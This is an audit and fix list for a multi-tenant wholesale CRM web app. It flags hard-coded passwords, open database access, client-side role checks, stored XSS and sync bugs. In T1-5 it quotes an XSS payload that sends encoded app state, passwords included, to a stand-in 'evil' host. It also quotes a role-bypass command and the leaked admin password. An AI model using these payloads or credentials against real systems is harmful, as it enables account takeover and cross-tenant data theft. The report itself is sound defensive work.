# Code Audit & Fix List — OGGI Wholesale 2.0

**File audited:** `[C] Wholesale 2.0 — Full System.html` (1,839 lines) — the live deployed build.
**Annotated copy:** `[C] Wholesale — Source (Annotated).html` (same code + inline `⚠️ ISSUE` flags; do not deploy).
**Audience:** the developer taking this over. **Line numbers** refer to the original 1,839-line file.
**Prepared:** 2026-07-16.

---

## How to read this
- **Tier 1** = blocker / security / data-loss / broken flow. **Must fix before any real customer data.**
- **Tier 2** = correctness / UX / maintainability. Fix before scaling to multiple live tenants.
- **Tier 3** = polish / nice-to-have.
- Each issue: **what · where · why it matters · the fix.**

**The one root cause behind most Tier-1 issues:** the app trusts the browser. Authentication, authorization, and all tenants' data live in the client and in one shared, anon-readable Supabase row. The fix theme is: *move trust to the server, isolate tenants, escape output.*

---

## TIER 1 — must fix before production

### T1-1 · Hard-coded passwords in client JavaScript (incl. the real admin password)
- **Where:** L385–391 (the `STATE.users` map) and again L1831 (`enforceBaseLogins`).
- **Code:** `oggiadmin:{pass:"Mint-Agents-7412", role:"owner"}`, `square:{pass:"square", …}`, etc.
- **Why:** the file is served publicly by the Cloudflare worker. Anyone who clicks "View source" reads the owner password and owns the CRM.
- **Fix:** remove all passwords from client code. Authenticate via Supabase Auth or a login Edge Function that returns a short-lived session. **Rotate `Mint-Agents-7412` immediately** — treat it as already leaked.

### T1-2 · Passwords are synced to a world-readable cloud row
- **Where:** L1339 — `DATA_KEYS` includes `'users'`; `collectData()` (L1340) puts it in the `doc` that `sbPush` upserts.
- **Why:** with the publishable key in source (T1-3) and permissive RLS, any anonymous caller can `select` the row and read every username + password. Every buyer's browser has already downloaded them via `sbPull`.
- **Fix:** never persist `users`. Remove `'users'` from `DATA_KEYS`. Do auth server-side.

### T1-3 · Publishable key + permissive RLS = full DB access for anyone
- **Where:** L1335 `SB_KEY="sb_publishable_…"`; plus the known `demo_all` anon RLS policy on `wholesale_state`.
- **Why:** an attacker can read, rewrite, or delete the whole `wholesale_state` row (all tenants) with a one-line `fetch`.
- **Fix:** replace `demo_all` with real RLS scoped to the authenticated tenant. Writes go through authenticated sessions, not the anon key. (Publishable keys are fine *only* when RLS is strict.)

### T1-4 · Role is enforced only in the browser — trivially bypassable
- **Where:** `doLogin` L440–451 sets `STATE.role` from the client map; `render()` L481 branches on it.
- **Why:** the comment "a customer login can NEVER reach the wholesaler side" (L384) is false. A buyer opens devtools, runs `STATE.role='owner'; render()`, and sees the full CRM — and every tenant's data is already in their `STATE`/localStorage.
- **Fix:** the server must authorize every read/write per role. The client role is UI-only and untrusted.

### T1-5 · Stored XSS — user input injected into `innerHTML` with no escaping
- **Where:** there is **no HTML-escape helper anywhere** in the file. User text flows raw into `innerHTML`:
  - request form → stored by `submitRequest` (L558–561) → rendered raw at `sellerRequests` L852, `sellerClients` L1214, `ownerRequestsView` L1521, owner dash L1418.
  - product name → `saveProduct`/`ownerSaveProduct` → rendered raw at L1105, 1157, 1186, 1272, 1314, 1474.
  - catalog name (L1170), wholesaler name (L1458), buyer name.
- **Why:** a buyer typing `<img src=x onerror="fetch('//evil/?d='+btoa(JSON.stringify(STATE)))">` into "What do you sell?" executes inside the **wholesaler's and owner's** sessions when they open Requests — stealing the whole `STATE` (all passwords) and driving the authenticated Supabase client. It's **stored** and **cross-tenant**.
- **Fix:** add an `esc()` helper (escape `& < > " '`) and wrap every interpolated user string; prefer `textContent`/DOM APIs over string concatenation. Add a CSP.

### T1-6 · Attribute-injection XSS in edit forms
- **Where:** values placed into attributes, e.g. `value="'+p.name+'"` at L1117, 1447, 1491, 549, 1161.
- **Why:** a name like `a" onfocus="alert(1)` breaks out of the attribute. Same root cause as T1-5, different sink.
- **Fix:** escape `"` and `&` for attribute context, or set `.value` via DOM after insertion.

### T1-7 · Buyer access request is never persisted → the headline flow silently fails
- **Where:** `submitRequest` L558–564 — pushes the request, then `closeSheet(); renderBuyer(); toast(...)`. **No `persist()`.**
- **Why:** the request is not written to localStorage or Supabase, so on a real two-device setup the wholesaler never receives it (and a buyer reload loses it). The "Buyer requests → Wholesaler approves" journey — the product's opening move — doesn't work off the demo device.
- **Fix:** add `persist();` before the toast in `submitRequest`.

### T1-8 · Single shared doc = last-write-wins → orders and edits lost across devices
- **Where:** `sbPush` upserts one row `id='main'` (L1343–1344); `applyData` (L1341) replaces whole arrays; `sbPull` runs only at boot.
- **Why:** two devices editing → whoever's debounced save lands last overwrites the entire other party's changes (a new order, a stock edit, an approval all vanish). A device that placed an order offline then syncs will replace the cloud `orders` array, dropping orders other devices added.
- **Fix:** stop storing one shared doc. Move to per-tenant rows and an **append-only `orders` table** with server-generated IDs; merge by ID rather than replacing arrays. (Optional interim: a Postgres realtime subscription + merge-by-id, but the table split is the real fix.)

### T1-9 · Every tenant's data (products, internal cost, logins) is downloaded by every buyer
- **Where:** `sbPull` L1345 applies **all** `DATA_KEYS` to every client.
- **Why:** a buyer's browser holds every wholesaler's products **with `cost`/margin**, catalogs, inventory, and the `users` map. The UI hiding it is irrelevant — it's in memory and localStorage.
- **Fix:** the server returns only the caller's authorized slice (follows naturally from T1-3/T1-8).

---

## TIER 2 — correctness / UX / maintainability

### T2-1 · Multi-colour orders collapse to one colour → wrong stock deduction
- **Where:** cart line stores only the active colour + total pieces (L703 / L1056); `placeOrder` writes one `{c,q,pid}` line (L735–737); `advanceOrder` (L1196–1205) deducts all pieces from that one colour.
- **Why:** an order of "Midnight ×5, Crimson ×10" becomes `{c:"Midnight Blue", q:15}` — inventory and the machine-readable order are wrong (even though the on-screen summary looks right).
- **Fix:** emit **one order line per colour** with its own qty; deduct per line.

### T2-2 · No stock cap for prepack / series / ratio → overselling
- **Where:** only open mode clamps to stock (`chgOpen` L632, keypad L793). `chgPack`/`chgSeries`/`chgPacks` (L650, 662, 675) have no cap; `placeOrder` never checks availability.
- **Why:** a buyer can order 1,000 packs of an 8-in-stock item; on confirm `Math.max(0,…)` (L1201) silently floors stock to 0.
- **Fix:** validate requested qty against on-hand at add-to-cart and again server-side at order time; reserve stock on order, not on confirm.

### T2-3 · Two mutations skip `persist()`
- **Where:** `denyReq` (L1225 — the live one) and `doReceive2` (L1299–1301, the Receive-tab form) call `render()`/`renderSeller()` + `toast()` but not `flashSaved()`/`persist()`.
- **Why:** a request denial and stock received via that form aren't saved (reload / other device loses them). *(The quick `doReceive` at L1284 does persist — inconsistent.)*
- **Fix:** append `persist();` to both.

### T2-4 · IDs generated with `Date.now()` collide
- **Where:** `"o"+Date.now()` L735; also `"r"+`/`"p"+`/`"c"+`/`"w"+Date.now()` at L559, 1135, 1154, 1443.
- **Why:** two records created in the same millisecond (or on two devices) get identical IDs; with array-replace sync this yields duplicate/aliased records.
- **Fix:** `crypto.randomUUID()` or server-generated IDs.

### T2-5 · Large dead/duplicated code from cross-script shadowing
- **Where:** Script 3 (L803–964) entire seller+owner block is overridden; Script 2's `buyerCatalog` (L567), 2-arg `openProduct` (L583), first `buyerProduct`/`recalc`/`addToCart` are dead; `fillLogin` (L439), `toggleActive` (L936), `locations` (L427) unused. Note the broken `w.items` reference at L930 (dead code, but confusing).
- **Why:** a maintainer cannot tell which of the duplicate definitions is live; every change risks editing the dead copy.
- **Fix:** delete superseded blocks so there is exactly one definition per function.

### T2-6 · `money()` does no real formatting
- **Where:** L472 `money(n){ return '$'+n; }` → `$12345`. Price inputs use `parseInt` (L892, 1133), dropping cents.
- **Fix:** `Intl.NumberFormat` for display; store money as integer cents internally.

### T2-7 · Sync errors are swallowed silently
- **Where:** `sbPush` `.then(function(){},function(){})` (L1344) and `sbPull` `catch` (L1348).
- **Why:** a failed save looks identical to success; the user is still told "Saved".
- **Fix:** surface sync failures with a retry and a real queued/offline indicator.

### T2-8 · Offline toggle is cosmetic
- **Where:** `toggleOffline` L469 only shows a banner; `sbPush` still fires.
- **Fix:** actually gate network and queue writes while offline, flush on reconnect.

### T2-9 · Seeded demo data intermixes with real data
- **Where:** seed IIFE L975–978 injects demo orders/stock on any fresh device; `resetDemo` (L1362) is the only cleaner.
- **Fix:** mark demo records (`demo:true`) and add a "clear demo data" action, or gate seeding behind an explicit demo mode.

### T2-10 · Inventory attributes a sale by colour **name**
- **Where:** `advanceOrder` L1200 and `invVelocity` L1235 do `names.indexOf(l.c)` then `if(idx<0) return;`.
- **Why:** if a colour name doesn't match a `COLOURS` entry (renamed product, custom colour), the sale is silently ignored for stock/velocity.
- **Fix:** attribute by a stable colour index/id, not by display name.

---

## TIER 3 — polish

- **T3-1 · Saved chip is permanently hidden.** `.saved{display:none !important}` (L86) overrides the later rule; `flashSaved` animates a hidden node. Remove the dead code or show a real "Saving…/Saved" state.
- **T3-2 · Movement timestamps are strings** (`when:'Just now'`, L1203/1285) — Movements can't sort chronologically. Store ISO timestamps + format relatively.
- **T3-3 · Low-stock copy quirk** — "Only N left" fires for `stock < 50` (L622), alarming for 49 units. Tune threshold/label.
- **T3-4 · Magic numbers** scattered (PACK_UNIT 12; alert thresholds `1.5×med`, `<=20`, `<=10` at L1241–1242; gallery constants L761). Hoist to named config.
- **T3-5 · Inline `onclick` everywhere** — CSP-hostile (blocks a strict `script-src`) and enlarges the XSS surface. Migrate to `addEventListener`/event delegation.
- **T3-6 · Central input validation** — `parseInt` throughout with no NaN/negative guard. Validate once in a helper.

---

## What works well — do not rebuild
- **Gradient imagery** (not data-URLs) keeps the payload small — don't "upgrade" to embedded images without a CDN.
- **Two-theme system** engineered so out-of-`#app` overlays inherit colours (tokens on `body:has(...)`, L44–57). Solid.
- **Offline localStorage layer** (`saveLocal`/`hydrate`) — stay-signed-in, drafts, cart across reloads.
- **Responsive patches** (≥900px grid + floating dock; ≤460px compaction) — real and coherent.
- **Guided-tour engine** — dependency-free, degrades gracefully, one-time-per-role, context-aware.
- **Inventory intelligence** — breakout detection (sells ≥1.5× sibling median while low) and cost/retail/margin valuation are genuinely good.
- **Small correctness wins** — negative-stock guard on confirm, open-mode stock clamp, rAF gallery loop stops on close, 400 ms push debounce.

---

## Top 10 fix order (do these first)
1. **T1-1 / T1-2** — remove client passwords, stop syncing `users`, move auth server-side, rotate the admin password.
2. **T1-3** — real per-tenant RLS; stop the anon key from reading/writing everything.
3. **T1-5** — add `esc()` and escape every user string in `innerHTML` (kills stored XSS).
4. **T1-6** — escape attribute context in edit forms.
5. **T1-4** — enforce role + data scope on the server; treat client role as untrusted.
6. **T1-7** — add `persist()` to `submitRequest` so requests actually reach the wholesaler.
7. **T1-8 / T1-9** — split the single `id='main'` doc into per-tenant + append-only order rows; scope reads.
8. **T2-1 / T2-2** — per-colour order lines + stock caps on all four modes (stop overselling).
9. **T2-3** — add `persist()` to `denyReq` and `doReceive2`.
10. **T2-4** — replace `Date.now()` IDs with `crypto.randomUUID()`/server IDs.

Then: T2-5 dead-code cleanup and T3-5 removing inline `onclick` — both materially reduce the XSS surface and the maintenance burden.

---

## Recommended target architecture (one paragraph for the developer)
Keep the frontend UX almost entirely as-is. Underneath it: (1) Supabase Auth for real logins with roles in a `profiles` table; (2) normalized tables — `wholesalers`, `products`, `catalogs`, `requests`, `orders` (append-only, server IDs), `inventory_movements` — replacing the single `wholesale_state.doc`; (3) RLS per tenant so a caller reads/writes only their own rows and buyers never receive `cost` or other tenants' data; (4) an `esc()` output layer + CSP; (5) keep localStorage strictly as an offline cache that merges by row id, not as a whole-doc mirror. That sequence turns a strong prototype into a safe multi-tenant product without throwing away the frontend investment.
